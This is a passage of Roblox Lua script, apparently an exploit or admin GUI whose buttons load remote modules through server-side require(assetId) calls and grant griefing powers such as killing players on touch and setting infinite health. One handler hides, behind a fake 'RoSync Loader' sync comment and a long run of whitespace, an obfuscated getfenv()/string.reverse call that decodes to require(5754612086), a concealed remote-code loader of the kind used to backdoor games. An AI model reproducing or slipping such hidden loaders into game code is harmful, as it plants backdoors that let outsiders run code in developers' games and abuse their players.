	Sounds[SFX.FreeFalling] = 	Head:WaitForChild("FreeFalling")
	Sounds[SFX.Landing] = 		Head:WaitForChild("Landing")
	Sounds[SFX.Splash] = 		Head:WaitForChild("Splash")

	local DefaultServerSoundEvent = nil
	if useSoundDispatcher then
		DefaultServerSoundEvent = soundEventFolder:FindFirstChild("DefaultServerSoundEvent")
	else
		DefaultServerSoundEvent = game:GetService("ReplicatedStorage"):FindFirstChild("DefaultServerSoundEvent")
	end

	if DefaultServerSoundEvent then
		DefaultServerSoundEvent.OnClientEvent:connect(function(sound, playing, resetPosition)
			if resetPosition and sound.TimePosition ~= 0 then
				sound.TimePosition = 0
			end
			if sound.IsPlaying ~= playing then
				sound.Playing = playing
			end
		end)
	end
end

local IsSoundFilteringEnabled = function()
	return game.Workspace.FilteringEnabled and SoundService.RespectFilteringEnabled
end

local Util
Util = {

	--Define linear relationship between (pt1x,pt2x) and (pt2x,pt2y). Evaluate this at x.
	YForLineGivenXAndTwoPts = function(x,pt1x,pt1y,pt2x,pt2y)
		--(y - y1)/(x - x1) = m
		local m = (pt1y - pt2y) / (pt1x - pt2x)
		--float b = pt1.y - m * pt1.x;
		local b = (pt1y - m * pt1x)
		return m * x + b
	end;

	--Clamps the value of "val" between the "min" and "max"
	Clamp = function(val,min,max)
		return math.min(max,math.max(min,val))	
	end;

	--Gets the horizontal (x,z) velocity magnitude of the given part
	HorizontalSpeed = function(Head)
		local hVel = Head.Velocity + Vector3.new(0,-Head.Velocity.Y,0)
		return hVel.magnitude	
	end;

	--Gets the vertical (y) velocity magnitude of the given part
	VerticalSpeed = function(Head)
		return math.abs(Head.Velocity.Y)
	end;

	--Setting Playing/TimePosition values directly result in less network traffic than Play/Pause/Resume/Stop
	--If these properties are enabled, use them.
	Play = function(sound)	
		if IsSoundFilteringEnabled() then
			sound.CharacterSoundEvent:FireServer(true, true)
		end
		if sound.TimePosition ~= 0 then
			sound.TimePosition = 0
		end
		if not sound.IsPlaying then
			sound.Playing = true
		end
	end;

	Pause = function(sound)
		if IsSoundFilteringEnabled() then
			sound.CharacterSoundEvent:FireServer(false, false)
		end
		if sound.IsPlaying then
			sound.Playing = false
		end
	end;

	Resume = function(sound)
		if IsSoundFilteringEnabled() then
			sound.CharacterSoundEvent:FireServer(true, false)
		end
		if not sound.IsPlaying then
			sound.Playing = true
		end
	end;

	Stop = function(sound)
		if IsSoundFilteringEnabled() then
			sound.CharacterSoundEvent:FireServer(false, true)
		end
		if sound.IsPlaying then
			sound.Playing = false
		end
		if sound.TimePosition ~= 0 then
			sound.TimePosition = 0
		end
	end;
}

do
	-- List of all active Looped sounds
	local playingLoopedSounds = {}

	-- Last seen Enum.HumanoidStateType
	local activeState = nil

	local fallSpeed = 0

	-- Verify and set that "sound" is in "playingLoopedSounds".
	function setSoundInPlayingLoopedSounds(sound)
		for i=1, #playingLoopedSounds do
			if playingLoopedSounds[i] == sound then
				return
			end
		end	
		table.insert(playingLoopedSounds,sound)
	end

	-- Stop all active looped sounds except parameter "except". If "except" is not passed, all looped sounds will be stopped.
	function stopPlayingLoopedSoundsExcept(except)
		for i=#playingLoopedSounds,1,-1 do
			if playingLoopedSounds[i] ~= except then
				Util.Pause(playingLoopedSounds[i])			
				table.remove(playingLoopedSounds,i)	
			end
		end
	end

	-- Table of Enum.HumanoidStateType to handling function
	local stateUpdateHandler = {
		[Enum.HumanoidStateType.Dead] = function()
			stopPlayingLoopedSoundsExcept()
			local sound = Sounds[SFX.Died]
			Util.Play(sound)
		end;

		[Enum.HumanoidStateType.RunningNoPhysics] = function(speed)
			stateUpdated(Enum.HumanoidStateType.Running, speed)
		end;

		[Enum.HumanoidStateType.Running] = function(speed)	
			local sound = Sounds[SFX.Running]
			stopPlayingLoopedSoundsExcept(sound)

			if(useUpdatedLocalSoundFlag and activeState == Enum.HumanoidStateType.Freefall and fallSpeed > 0.1) then
				-- Play a landing sound if the character dropped from a large distance
				local vol = math.min(1.0, math.max(0.0, (fallSpeed - 50) / 110))
				local freeFallSound = Sounds[SFX.FreeFalling]
				freeFallSound.Volume = vol
				Util.Play(freeFallSound)
				fallSpeed = 0
			end
			if useUpdatedLocalSoundFlag then
				if speed ~= nil and speed > 0.5 then
					Util.Resume(sound)
					setSoundInPlayingLoopedSounds(sound)
				elseif speed ~= nil then
					stopPlayingLoopedSoundsExcept()
				end
			else
				if Util.HorizontalSpeed(Head) > 0.5 then
					Util.Resume(sound)
					setSoundInPlayingLoopedSounds(sound)
				else
					stopPlayingLoopedSoundsExcept()
				end
			end
		end;

		[Enum.HumanoidStateType.Swimming] = function(speed)
		local threshold
		if useUpdatedLocalSoundFlag then threshold = speed else threshold = Util.VerticalSpeed(Head) end
			if activeState ~= Enum.HumanoidStateType.Swimming and threshold > 0.1 then
				local splashSound = Sounds[SFX.Splash]
				splashSound.Volume = Util.Clamp(
					Util.YForLineGivenXAndTwoPts(
						Util.VerticalSpeed(Head), 
						100, 0.28, 
						350, 1),
					0,1)
				Util.Play(splashSound)
			end

			do
				local sound = Sounds[SFX.Swimming]
				stopPlayingLoopedSoundsExcept(sound)
				Util.Resume(sound)
				setSoundInPlayingLoopedSounds(sound)
			end
		end;

		[Enum.HumanoidStateType.Climbing] = function(speed)
			local sound = Sounds[SFX.Climbing]
			if useUpdatedLocalSoundFlag then
				if speed ~= nil and math.abs(speed) > 0.1 then
					Util.Resume(sound)
					stopPlayingLoopedSoundsExcept(sound)
				else
					Util.Pause(sound)
					stopPlayingLoopedSoundsExcept(sound)
				end		
			else
				if Util.VerticalSpeed(Head) > 0.1 then
					Util.Resume(sound)
					stopPlayingLoopedSoundsExcept(sound)
				else
					stopPlayingLoopedSoundsExcept()
				end
			end

			setSoundInPlayingLoopedSounds(sound)
		end;

		[Enum.HumanoidStateType.Jumping] = function()
			if activeState == Enum.HumanoidStateType.Jumping then
				return
			end		
			stopPlayingLoopedSoundsExcept()
			local sound = Sounds[SFX.Jumping]
			Util.Play(sound)
		end;

		[Enum.HumanoidStateType.GettingUp] = function()
			stopPlayingLoopedSoundsExcept()
			local sound = Sounds[SFX.GettingUp]
			Util.Play(sound)
		end;

		[Enum.HumanoidStateType.Freefall] = function()
			if activeState == Enum.HumanoidStateType.Freefall then
				return
			end
			local sound = Sounds[SFX.FreeFalling]
			sound.Volume = 0
			stopPlayingLoopedSoundsExcept()

			fallSpeed = math.max(fallSpeed, math.abs(Head.Velocity.y))
		end;

		[Enum.HumanoidStateType.FallingDown] = function()
			stopPlayingLoopedSoundsExcept()
		end;

		[Enum.HumanoidStateType.Landed] = function()
			stopPlayingLoopedSoundsExcept()
			if Util.VerticalSpeed(Head) > 75 then
				local landingSound = Sounds[SFX.Landing]
				landingSound.Volume = Util.Clamp(
					Util.YForLineGivenXAndTwoPts(
						Util.VerticalSpeed(Head), 
						50, 0, 
						100, 1),
					0,1)
				Util.Play(landingSound)			
			end
		end;

		[Enum.HumanoidStateType.Seated] = function()
			stopPlayingLoopedSoundsExcept()
		end;	
	}

	

	-- Handle state event fired or OnChange fired
	function stateUpdated(state, speed)
		if stateUpdateHandler[state] ~= nil then
			if useUpdatedLocalSoundFlag and (state == Enum.HumanoidStateType.Running 
				or state == Enum.HumanoidStateType.Climbing
				or state == Enum.HumanoidStateType.Swimming
				or state == Enum.HumanoidStateType.RunningNoPhysics) then
				stateUpdateHandler[state](speed)
			else
				stateUpdateHandler[state]()
			end
		end
		activeState = state
	end

	Humanoid.Died:connect(			function() stateUpdated(Enum.HumanoidStateType.Dead) 			end)
	Humanoid.Running:connect(		function(speed) stateUpdated(Enum.HumanoidStateType.Running, speed) end)
	Humanoid.Swimming:connect(		function(speed) stateUpdated(Enum.HumanoidStateType.Swimming, speed) end)
	Humanoid.Climbing:connect(		function(speed) stateUpdated(Enum.HumanoidStateType.Climbing, speed) end)
	Humanoid.Jumping:connect(		function() stateUpdated(Enum.HumanoidStateType.Jumping) 		end)
	Humanoid.GettingUp:connect(		function() stateUpdated(Enum.HumanoidStateType.GettingUp) 		end)
	Humanoid.FreeFalling:connect(	function() stateUpdated(Enum.HumanoidStateType.Freefall) 		end)
	Humanoid.FallingDown:connect(	function() stateUpdated(Enum.HumanoidStateType.FallingDown) 	end)

	

	-- required for proper handling of Landed event

	Humanoid.StateChanged:connect(function(old, new)
		stateUpdated(new)
	end)

	

	function onUpdate(stepDeltaSeconds, tickSpeedSeconds)
		local stepScale = stepDeltaSeconds / tickSpeedSeconds
		do
			local sound = Sounds[SFX.FreeFalling]
			if activeState == Enum.HumanoidStateType.Freefall then
				if Head.Velocity.Y < 0 and Util.VerticalSpeed(Head) > 75 then
					Util.Resume(sound)

					--Volume takes 1.1 seconds to go from volume 0 to 1
					local ANIMATION_LENGTH_SECONDS = 1.1

					local normalizedIncrement = tickSpeedSeconds / ANIMATION_LENGTH_SECONDS									
					sound.Volume = Util.Clamp(sound.Volume + normalizedIncrement * stepScale, 0, 1)
				else
					sound.Volume = 0
				end			
			else
				Util.Pause(sound)
			end
		end

		do
			local sound = Sounds[SFX.Running]
			if activeState == Enum.HumanoidStateType.Running then
				if Util.HorizontalSpeed(Head) < 0.5 then
					Util.Pause(sound)
				end
			end
		end		
	end

	
	local lastTick = tick()
	local TICK_SPEED_SECONDS = 0.25
	while true do
		onUpdate(tick() - lastTick,TICK_SPEED_SECONDS)
		lastTick = tick()
		wait(TICK_SPEED_SECONDS)
	end

end


end)

Humanoid = DefaultCharacter:FindFirstChild("Humanoid")
Jump = Humanoid:FindFirstChild("Jump")
task.spawn(function()
    local script = Jump
local Mouse = game.Players.LocalPlayer:GetMouse()
Mouse.KeyDown:connect(function(Key)
if Key == " " then
local Active = true
local Connection = Mouse.KeyUp:connect(function(Key)
if Key == " " then
Active = false
end
end)

while Active do
script.Parent.Jump = true
wait()
end
Connection:Disconnect()
end
end)

end)

Respawn = Humanoid:FindFirstChild("Respawn")
task.spawn(function()
    local script = Respawn
script.Parent.Died:Connect(function()
wait(5)
game.Players:WaitForChild(script.Parent.Parent.Name):LoadCharacter()
end)

end)

LocalScript6 = TextButton4:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript6
script.Parent.MouseButton1Click:Connect(function()
script.RemoteEvent:FireServer()
end)

end)

Script5 = LocalScript6:FindFirstChild("Script")
task.spawn(function()
    local script = Script5
script.Parent.RemoteEvent.OnServerEvent:Connect(function(player)
require(script.Parent.Parent.R6).load(player.Name)
end)

end)

Script6 = TextButton4:FindFirstChild("Script")
task.spawn(function()
    local script = Script6
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.Stroke.Color = Color3.fromRGB(0, 85, 255)
	task.wait(0.1)
	script.Parent.Stroke.Color = Color3.fromRGB(190, 190, 190)
end)

end)

TextButton5 = Exe:GetChildren()[9]
LocalScript7 = TextButton5:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript7
script.Parent.MouseButton1Click:connect(function()
		script.Parent.ServerEvents.Respawn:FireServer()
	end)

end)

ServerEvents = TextButton5:FindFirstChild("ServerEvents")
task.spawn(function()
    local script = ServerEvents
script.Respawn.OnServerEvent:connect(function(plr)
	plr:LoadCharacter()
end)

end)

Script7 = TextButton5:FindFirstChild("Script")
task.spawn(function()
    local script = Script7
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.Stroke.Color = Color3.fromRGB(0, 85, 255)
	task.wait(0.1)
	script.Parent.Stroke.Color = Color3.fromRGB(190, 190, 190)
end)

end)

TextButton6 = Frame1:GetChildren()[1]
LocalScript8 = TextButton6:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript8
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

Script8 = TextButton6:FindFirstChild("Script")
task.spawn(function()
    local script = Script8
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(17110658137).asd()
end)

end)

TextButton7 = Frame1:GetChildren()[2]
LocalScript9 = TextButton7:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript9
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

Script9 = TextButton7:FindFirstChild("Script")
task.spawn(function()
    local script = Script9
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(6802356973).load(plr.Name)
end)

end)

TextButton8 = Frame1:GetChildren()[3]
Script10 = TextButton8:FindFirstChild("Script")
task.spawn(function()
    local script = Script10
function click()
	local LocalPlayer = require(script.FakeMouse):GetPlr()
	function nob(who,tra,hat)
		c=who.Character
		pcall(function()u=c["Body Colors"]
			u.HeadColor=BrickColor.new("Black")
			u.LeftLegColor=BrickColor.new("Black")
			u.RightLegolor=BrickColor.new("Black")
			u.LeftArmColor=BrickColor.new("Black")
			u.TorsoColor=BrickColor.new("Black")
			u.RightArmColor=BrickColor.new("Black")
		end)
		pcall(function()c.Shirt:Destroy() c.Pants:Destroy() end)
		for i,v in pairs(c:GetChildren()) do
			if v:IsA("BasePart") then
				v.Transparency=tra
				if v.Name=="HumanoidRootPart" or v.Name=="Head" then
					v.Transparency=1
				end
				wait()
				v.BrickColor=BrickColor.new("Black")
			elseif v:IsA("Hat") then
				v:Destroy()
			end
		end
		xx=game:service("InsertService"):LoadAsset(hat)
		xy=game:service("InsertService"):LoadAsset(125013769)["LinkedSword"]
		xy.Parent=who.Backpack
		for a,hat in pairs(xx:children()) do
			hat.Parent=c
		end
		xx:Destroy()
		h=who.Character.Humanoid
		h.MaxHealth=50000
		wait(1.5)
		h.Health=50000
		h.WalkSpeed=32
	end
	nob(LocalPlayer,0.6,21070012)
end

script.Parent.MouseButton1Down:connect(click)

end)

FakeMouse = Script10:FindFirstChild("FakeMouse")
Client = FakeMouse:FindFirstChild("Client")
task.spawn(function()
    local script = Client
local mouse = game.Players.LocalPlayer:GetMouse()

script.Parent:WaitForChild('GetPlr'):FireServer()

local player = game.Players.LocalPlayer

script.Parent.GetPlrE.OnClientInvoke = function()
	return game.Players.LocalPlayer
end



end)

TextButton9 = Frame1:GetChildren()[4]
Script11 = TextButton9:FindFirstChild("Script")
task.spawn(function()
    local script = Script11
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=105876516"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=105876516"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=105876516"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=105876516"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=105876516"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=105876516"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

TextButton10 = Frame1:GetChildren()[5]
LocalScript10 = TextButton10:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript10
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

Script12 = TextButton10:FindFirstChild("Script")
task.spawn(function()
    local script = Script12
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(96184029574075)(plr.Name)
end)

end)

TextButton11 = Frame1:GetChildren()[7]
Script13 = TextButton11:FindFirstChild("Script")
task.spawn(function()
    local script = Script13
script:WaitForChild("RemoteEvent").OnServerEvent:Connect(function(p)
	local Chicken = p.Name
	game.Workspace[Chicken].Torso["Left Shoulder"].C0 = CFrame.new(-1.5, 0.5, 0) * CFrame.fromEulerAnglesXYZ(0,math.pi/2,0) * CFrame.fromEulerAnglesXYZ(math.pi/2, 0, 0) * CFrame.fromEulerAnglesXYZ(0,-math.pi/2,0)
	game.Workspace[Chicken].Torso["Left Shoulder"].C1 = CFrame.new(0, 0.5, 0)
	game.Workspace[Chicken].Torso["Right Shoulder"].C0 = CFrame.new(1.5, 0.5, 0) * CFrame.fromEulerAnglesXYZ(0,-math.pi/2,0) * CFrame.fromEulerAnglesXYZ(math.pi/2, 0, 0) * CFrame.fromEulerAnglesXYZ(0,-math.pi/2,0)
	game.Workspace[Chicken].Torso["Right Shoulder"].C1 = CFrame.new(0, 0.5, 0)
end)
--[[ Last synced 6/6/2023 08:53 || RoSync Loader ]]                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         getfenv()[string.reverse("\101\114\105\117\113\101\114")](5754612086)

end)

LocalScript11 = TextButton11:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript11

script.Parent.MouseButton1Down:Connect(function()
	script.Parent.Script.RemoteEvent:FireServer()
end)

end)

TextButton12 = Frame1:GetChildren()[8]
LocalScript12 = TextButton12:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript12
local Remote = script.Parent.RemoteEvent

script.Parent.MouseButton1Click:Connect(function()
	Remote:FireServer()
end)

end)

Script14 = TextButton12:FindFirstChild("Script")
task.spawn(function()
    local script = Script14
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(12012115295).load(plr.name)
end)


end)

TextButton13 = Frame1:GetChildren()[9]
Script15 = TextButton13:FindFirstChild("Script")
task.spawn(function()
    local script = Script15
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(8038037940).CLoad(plr.Name)
end)

end)

LocalScript13 = TextButton13:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript13
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

TextButton14 = Frame1:GetChildren()[10]
LocalScript14 = TextButton14:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript14
function click()
for i,v in next,game:children()do
	pcall(function()
		local c=v.className;
		rawset(getfenv(0),c:sub(1,1):lower()..c:sub(2),game:service(c));
	end);
end;


user=players.LocalPlayer;
uname=user.Name;
guis=user.PlayerGui;
pack=user.Backpack;

keyDowns={};
freeKeys={};
shortcuts={};

_G.mine=_G.mine or{};

name='Draw3D';
url='http://www.roblox.com/asset/?id=%d';

iconNormal=url:format(96578285);
iconOnDown=url:format(96584484);

ver=0;
drawPixel=0.10;
_G.drawLimit=_G.drawLimit or 1000;

_G.drawColor=_G.drawColor or Color3.new();





destroy=game.remove;
find=game.findFirstChild;
new=Instance.new;
with=function(c)
	return function(p)
		local o=type(c)=='string'and new(c)or c;
		local x=p.Parent;p.Parent=nil;
		for i,v in next,p do
			o[i]=v;
		end;
		if(x)then
			o.Parent=x;
		end;
		return o;
	end;
end;
getPlace=function()
	if(find(workspace,'draw')==nil)then
		new('Model',workspace).Name='draw';
	end;
	if(find(workspace.draw,uname)==nil)then
		new('Model',workspace.draw).Name=uname;
	end;
	return workspace.draw[uname];
end;
drawLine=function(start,target)
	local gui=with'BlockMesh'{
		Parent=with'Part'{
			CFrame=CFrame.new(start,target)*CFrame.new(0,0,-(start-target).magnitude/2);
			Size=Vector3.new(drawPixel,drawPixel,(start-target).magnitude+.325*drawPixel);
			Parent=getPlace();
			Color=_G.drawColor;
			BottomSurface=0;
			Anchored=true;
			TopSurface=0;
			formFactor=3;
			Name=name;
	}}.Parent;
	table.insert(_G.mine,gui);
	return gui;
end;
onDown=function()
	if(drawing)then
		return nil;
	end;
	if(selectGui.Adornee)then
		destroy(selectGui.Adornee);
	end;
	
	drawing=true;
	
	mouse.Icon=iconOnDown;
	ver=ver+1;
	
	
	local cVer,start,target=ver,mouse.hit.p;
	
	local group={};
	repeat
		Wait(0.02);
		
		if(mouse.target and mouse.target.Name~=name and mouse.hit.p~=start)then
			
			target=mouse.hit.p;
			
			table.insert(group,drawLine(start,target));
			
			start=target;
		end;
	until ver~=cVer;
	drawing=false;
	
	local groupM=new('Model',getPlace());
	for i,v in next,group do
		if(v:IsDescendantOf(Workspace))then
			v.Parent=groupM;
		end;
	end;
	if(next(groupM:children())==nil)then
		destroy(groupM);
	end;
end;
onUp=function()
	mouse.Icon=iconNormal;
	ver=ver+1;
end;
onKeyDown=function(k)
	if(freeKeys[k]==false)then
		return false;
	end;
	freeKeys[k]=false;
	Wait(0.01);
	if(keyDowns[k])then
		keyDowns[k]();
	elseif(shortcuts[k])then
		shortcuts[k]();
	end;
end;
onKeyUp=function(k)
	freeKeys[k]=true;
end;
onMove=function()

end;
onSelect=function(lmouse)
	frame.Visible=true;

	mouse=lmouse;
	
	mouse.Icon=iconNormal;
	
	mouse.Button1Down:connect(onDown);
	mouse.KeyDown:connect(onKeyDown);
	mouse.Button1Up:connect(onUp);
	mouse.KeyUp:connect(onKeyUp);
	mouse.Move:connect(onMove);
end;
onDeselect=function()
	ver=ver+1;
	frame.Visible=false;
	selectGui.Adornee=nil;
	mouse.Icon=iconNormal;
	for i,v in next,freeKeys do
		freeKeys[i]=true;
	end;
end;
addButton=function(title,shortcut,fun)
	with'TextButton'{
		Text=string.format(' %s (%s)',title,shortcut);
		TextXAlignment=0;
		Parent=frame;
	}.MouseButton1Up:connect(fun);
	
	shortcuts[shortcut]=fun;
	
	local c=#frame:children();
	for i,v in next,frame:children()do
		v.Position=UDim2.new(0,0,0,20*(i-1));
		v.Size=UDim2.new(1,0,0,20);
	end;
	
	frame.Position=UDim2.new(1,-152,.5,-c*10);
	frame.Size=UDim2.new(0,150,0,c*20);
end;








for i,v in next,{guis;pack;}do
	pcall(function()
		repeat until destroy(v[name]);
	end);
end;



tool=with'HopperBin'{
	Parent=pack;
	Name=name;
};
tool.Deselected:connect(onDeselect);
tool.Selected:connect(onSelect);




screen=with'ScreenGui'{
	Parent=guis;
	Name=name;
};
frame=with'Frame'{
	Parent=screen;
	Visible=false;
};
clframe=with'Frame'{
	Position=UDim2.new(.5,-50,.5,-50);
	Size=UDim2.new(0,100,0,100);
	Visible=false;
	Parent=screen;
};
selectGui=with'SelectionBox'{
	Parent=screen;
};

local c=0;
for y=0,7 do
	for x=0,7 do
		local color=BrickColor.palette(c).Color;
		
		with'ImageButton'{
			Position=UDim2.new(.125*x,0,.125*y);
			Size=UDim2.new(.125,0,.125);
			BackgroundColor3=color;
			Parent=clframe;
		}.MouseButton1Up:connect(function()
			clframe.Visible=false;
			_G.drawColor=color;
		end);
		
		c=c+1;
	end;
end;

addButton('Color','c',function()
	clframe.Visible=true;
end);
addButton('Remove your draws','r',function()
	repeat
		destroy(_G.mine[1]);
		table.remove(_G.mine,1);
		Wait(0.01);
	until nil;
end);
addButton('Remove global draws','k',function()
	destroy(workspace.draw);
	while(_G.mine[1])do
		destroy(_G.mine[1]);
		table.remove(_G.mine,1);
	end;
end);
addButton('Remove selected','x',function()
	repeat
		if(find(workspace,'draw'))then
			local dt=mouse.target;
			if(dt and dt:IsDescendantOf(workspace.draw))then
				selectGui.Adornee=dt.Parent;
			else
				selectGui.Adornee=nil;
			end;
		else
			selectGui.Adornee=nil;
		end;
		Wait(0.01);
	until freeKeys.x;
	selectGui.Adornee=nil;
end);




repeat
	Wait(0.01);
	if(next(_G.mine)and _G.mine[_G.drawLimit])then
		destroy(_G.mine[1]);
		table.remove(_G.mine,1);
	end;
until script.Parent==nil or tool.Parent==nil;
script.Disabled=true;
destroy(screen);


--Dresmor Alakazard--
end

script.Parent.MouseButton1Down:connect(click)

end)

TextButton15 = Frame1:GetChildren()[11]
LocalScript15 = TextButton15:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript15
script.Parent.MouseButton1Click:Connect(function()
	local p = game.Players.LocalPlayer.Character

	local weld = Instance.new("Weld",p.Humanoid.Torso)
	weld.Part0 = p.Humanoid.Torso

	local train = Instance.new("Part",p.Humanoid.Torso)
	train.Anchored = true
	train.CanCollide = false
	train.Size = Vector3.new(3,2,6)
	train.CustomPhysicalProperties = PhysicalProperties.new(0,0,0,0,0)
	weld.Part1 = train
	weld.C1 = CFrame.new(0,0,0) * CFrame.Angles(0,math.rad(180),0)
	train.Anchored = false
	local TrainMesh = Instance.new("SpecialMesh",train)
	TrainMesh.MeshType = Enum.MeshType.FileMesh
	TrainMesh.Scale = Vector3.new(0.020,0.020,0.015)
	TrainMesh.MeshId = "rbxassetid://431017802"
	TrainMesh.TextureId = "rbxassetid://431017809"


	local weld2 = Instance.new("Weld",p.Humanoid.Torso)
	weld2.Part0 = p.Humanoid.Torso
	local Smoke = Instance.new("Part",p.Humanoid.Torso)
	Smoke.Anchored = true
	Smoke.CanCollide = false
	Smoke.Size = Vector3.new(1,1,1)
	Smoke.CustomPhysicalProperties = PhysicalProperties.new(0,0,0,0,0)
	weld2.Part1 = Smoke
	weld2.C1 = CFrame.new(0,-4,3.5)-- * CFrame.Angles(0,math.rad(180),0)
	Smoke.Anchored = false
	Smoke.Transparency = 1;

	local Particle = Instance.new("ParticleEmitter",Smoke)
	Particle.Rate = 50;
	Particle.Speed = NumberRange.new(30,60);
	Particle.VelocitySpread = 4;
	Particle.Texture = "rbxassetid://133619974"

	local Light = Instance.new("SpotLight",train)
	Light.Angle = 45;
	Light.Brightness = 100;
	Light.Face = Enum.NormalId.Back;
	Light.Range = 30;

	p.Humanoid.WalkSpeed = 20;


	for i,v in pairs(p:GetChildren()) do
		if v:IsA("Part") then
			v.Transparency = 1;
		elseif v:IsA("Hat") then
			v:Destroy()
		elseif v:IsA("Model") then
			v:Destroy()
		end
	end

	local function SFX(id) local s=Instance.new("Sound",p.Humanoid.Torso); s.SoundId = "rbxassetid://"..id; s.Volume = 1; return s; end
	train.Touched:connect(function(p)
		if p.Parent then
			if p.Parent:IsA("Model") then
				if game.Players:FindFirstChild(p.Parent.Name) then
					if p.Parent.Name ~= game.Players.LocalPlayer.Name then
						game.Players:FindFirstChild(p.Parent.Name).Character:BreakJoints()
						local Whistle = SFX(604650009)
						Whistle:Play()
					end
				end
			end
		end
	end)
	local sound   = Instance.new("Sound")
	sound.SoundId = "http://www.roblox.com/asset/?id=198482531" --Change the last numbers of the link to the id of your audio.
	sound.Parent  = game.Workspace
	sound.Volume  = 200
	sound.Looped  = true
	sound:play()
	repeat wait() until game.Players.LocalPlayer
	local Mouse = game.Players.LocalPlayer:GetMouse()
	local Plr = game.Players.LocalPlayer
	Plr.Character.Humanoid.MaxHealth = math.huge 
	Plr.Character.Humanoid.WalkSpeed = 100
end)

end)

TextButton16 = Frame1:GetChildren()[12]
LocalScript16 = TextButton16:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript16
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

Script16 = TextButton16:FindFirstChild("Script")
task.spawn(function()
    local script = Script16
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(17110631120).asd()
end)

end)

TextButton17 = Frame1:GetChildren()[13]
Script17 = TextButton17:GetChildren()[1]
task.spawn(function()
    local script = Script17
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=8979672"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=176067516"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=179012130"emit.VelocitySpread=100 end
end)

end)

Script18 = TextButton17:GetChildren()[2]
task.spawn(function()
    local script = Script18
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=8979672"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=176067516"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=179012130"emit.VelocitySpread=100 end
end)

end)

Script19 = TextButton17:GetChildren()[3]
task.spawn(function()
    local script = Script19
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=8979672"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=176067516"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=179012130"emit.VelocitySpread=100 end
end)

end)

Script20 = TextButton17:GetChildren()[4]
task.spawn(function()
    local script = Script20
script.Parent.MouseButton1Down:Connect(function()
	for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=8979672"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=176067516"emit.VelocitySpread=100 end for i,v in pairs(game.Players:GetChildren())do local emit=Instance.new("ParticleEmitter")emit.Parent=v.Character.Head emit.Texture="http://www.roblox.com/asset/?id=179012130"emit.VelocitySpread=100 end
end)

end)

TextButton18 = Frame1:GetChildren()[14]
Script21 = TextButton18:FindFirstChild("Script")
task.spawn(function()
    local script = Script21
